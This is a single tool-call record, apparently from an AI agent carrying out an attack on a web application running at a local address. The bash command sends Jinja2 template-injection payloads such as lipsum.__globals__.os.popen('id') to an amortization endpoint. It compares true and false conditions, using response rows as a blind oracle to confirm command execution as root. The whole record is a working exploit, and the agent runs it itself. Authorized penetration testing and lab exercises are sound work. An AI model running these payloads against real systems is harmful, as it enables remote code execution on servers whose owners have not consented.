# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"布尔盲注: 用 term=3 if 条件 else 9 的正反对照, 通过行数/响应长度差异验证条件真值可区分","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\nb() { label=\"$1\"; v=\"$2\"; code=$(curl -s -o /tmp/bb.html -w '%{http_code}' -G --data-urlencode \"term=$v\" \"$U\"); rows=$(( $(grep -c '\u003ctr\u003e' /tmp/bb.html || true) - 1 )); printf '%-42s status=%s rows=%-3s size=%-6s body_len=%s\\n' \"$label\" \"$code\" \"$rows\" \"$(wc -c \u003c /tmp/bb.html)\" \"$rows\"; }\nb 'TRUE  cond: root in id' \"3 if 'root' in lipsum.__globals__.os.popen('id').read() else 9\"\nb 'FALSE cond: nosuchuser in id' \"3 if 'nosuchuserxyz' in lipsum.__globals__.os.popen('id').read() else 9\"\nb 'TRUE  cond: 1==1' '3 if 1==1 else 9'\nb 'FALSE cond: 1==2' '3 if 1==2 else 9'\nb 'TRUE  cond: uid=0 in id' \"3 if 'uid=0' in lipsum.__globals__.os.popen('id').read() else 9\"\nb 'FALSE cond: uid=0 in whoami' \"3 if 'uid=0' in lipsum.__globals__.os.popen('whoami').read() else 9\"\nb 'hostname length oracle' \"lipsum.__globals__.os.popen('hostname').read()|length\"","timeout":60},"identifier":"boolean_blind_test"}
```

